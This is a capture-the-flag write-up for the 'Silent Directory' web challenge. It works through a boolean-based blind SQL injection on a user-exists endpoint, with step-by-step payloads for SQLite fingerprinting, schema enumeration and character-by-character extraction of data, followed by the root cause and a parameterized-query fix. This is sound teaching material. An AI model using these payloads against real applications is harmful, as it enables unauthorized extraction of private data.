# Silent Directory Write-up

## Challenge Information

- Challenge name: `Silent Directory`
- Category: Web
- Goal: extract the flag from the backend database using only blind behavior
- Flag: `FCTF{blind_boolean_bit_by_bit}`

## Vulnerability Overview

This challenge is vulnerable to blind boolean SQL injection in the `u` parameter of:

```text
GET /api/user-exists?u=<username>
```

The API only returns:

- `exists: true`
- `exists: false`

At first glance, this looks like very little information. However, if the input is interpolated directly into an SQL query, we can still ask the database true-or-false questions and extract data bit by bit.

## Step 1. Exploring the Endpoint

The challenge exposes a single interesting endpoint:

```text
GET /api/user-exists?u=alice
```

Quick testing showed:

- `u=alice` -> `exists=true`
- `u=bob` -> `exists=true`
- `u=admin` -> `exists=false`

From that behavior, the backend likely runs a query similar to:

```sql
SELECT ... FROM users WHERE username = '<input>'
```

## Step 2. Testing for SQL Injection

We first try:

```text
alice'--
```

The response is:

```json
{"exists":true,"ok":true}
```

This indicates that the single quote `'` breaks out of the SQL string and `--` comments out the rest of the query.

To confirm blind boolean SQL injection, we use a username that should not exist:

```text
zzzzz' OR 1=1--
zzzzz' OR 1=2--
```

The results are:

- `OR 1=1` -> `exists=true`
- `OR 1=2` -> `exists=false`

This is a clear sign of boolean-based blind SQL injection.

## Step 3. Fingerprinting the Database

We need to identify the DBMS in order to use the right syntax.

We try the following payloads:

```sql
zzzzz' OR EXISTS(SELECT 1 FROM sqlite_master)--
zzzzz' OR EXISTS(SELECT 1 FROM information_schema.tables)--
zzzzz' OR length(sqlite_version())>0--
zzzzz' OR length(version())>0--
```

The results are:

- `sqlite_master` -> true
- `sqlite_version()` -> true
- `information_schema` -> false
- `version()` -> false

So the backend is using:

- `SQLite`

## Step 4. Enumerating the Schema

In SQLite, schema metadata is stored in `sqlite_master`.

To count user tables:

```sql
zzzzz' OR (
  SELECT count(*)
  FROM sqlite_master
  WHERE type='table' AND name NOT LIKE 'sqlite_%'
)=2--
```

The result shows:

- there are `2` user tables

To extract table names character by character:

```sql
zzzzz' OR substr((
  SELECT name
  FROM sqlite_master
  WHERE type='table' AND name NOT LIKE 'sqlite_%'
  ORDER BY name
  LIMIT 1 OFFSET 0
),1,1)='s'--
```

Repeating this for each position gives:

- `secrets`
- `users`

## Step 5. Enumerating Columns

SQLite allows column metadata to be read using:

```sql
pragma_table_info('<table>')
```

To count the columns in `secrets`:

```sql
zzzzz' OR (
  SELECT count(*)
  FROM pragma_table_info('secrets')
)=2--
```

To extract column names one character at a time:

```sql
zzzzz' OR substr((
  SELECT name
  FROM pragma_table_info('secrets')
  LIMIT 1 OFFSET 0
),1,1)='i'--
```

The final result is:

- table `secrets` has 2 columns:
- `id`
- `flag`

## Step 6. Extracting the Flag

Once we know the table and column names, we can determine the flag length:

```sql
zzzzz' OR length((SELECT flag FROM secrets LIMIT 1))=30--
```

The result is:

- the flag length is `30`

Then we extract each character:

```sql
zzzzz' OR substr((SELECT flag FROM secrets LIMIT 1),1,1)='F'--
zzzzz' OR substr((SELECT flag FROM secrets LIMIT 1),2,1)='C'--
zzzzz' OR substr((SELECT flag FROM secrets LIMIT 1),3,1)='T'--
...
```

Repeating this process until the end yields:

```text
FCTF{blind_boolean_bit_by_bit}
```

## Step 7. Why Blind SQLi Is Still Enough

Even though the API does not directly return database contents, it still exposes an information channel:

- true condition -> `exists=true`
- false condition -> `exists=false`

That is a boolean oracle.

With this oracle, we can ask:

1. how many tables exist
2. what their names are
3. what columns they contain
4. how long a value is
5. what each character is

It is slower than direct SQLi, but still fully capable of extracting sensitive data.

## Step 8. Exploit Script

The exploit script is available here:

- [solve.py](</d:/ctf/iahn/Silent Directory/solve.py>)

The script performs these steps:

1. bootstrap the session through the gateway
2. confirm the blind SQL injection
3. enumerate the schema
4. extract `secrets.flag`

Run it with:

```powershell
cd "d:\ctf\iahn\Silent Directory"
python solve.py
```

## Step 9. Root Cause

The root cause is that the backend concatenates user input directly into an SQL query instead of using parameters.

An unsafe pattern would look like:

```python
query = f"SELECT 1 FROM users WHERE username = '{u}'"
```

This allows an attacker to inject input such as:

```sql
' OR 1=1--
```

and alter the query logic.

## Step 10. How to Fix It

The backend must use prepared statements or parameterized queries.

For example:

```python
cursor.execute("SELECT 1 FROM users WHERE username = ?", (u,))
```

Additionally:

1. never build SQL queries with string formatting
2. validate input length and format, but do not rely on validation alone
3. log and alert on suspicious input patterns

## Conclusion

This was a classic boolean-based blind SQL injection challenge:

1. identify quote and comment injection
2. confirm true/false query control
3. fingerprint SQLite
4. enumerate `sqlite_master`
5. locate the `secrets` table and `flag` column
6. extract the flag character by character

Final flag:

```text
FCTF{blind_boolean_bit_by_bit}
```
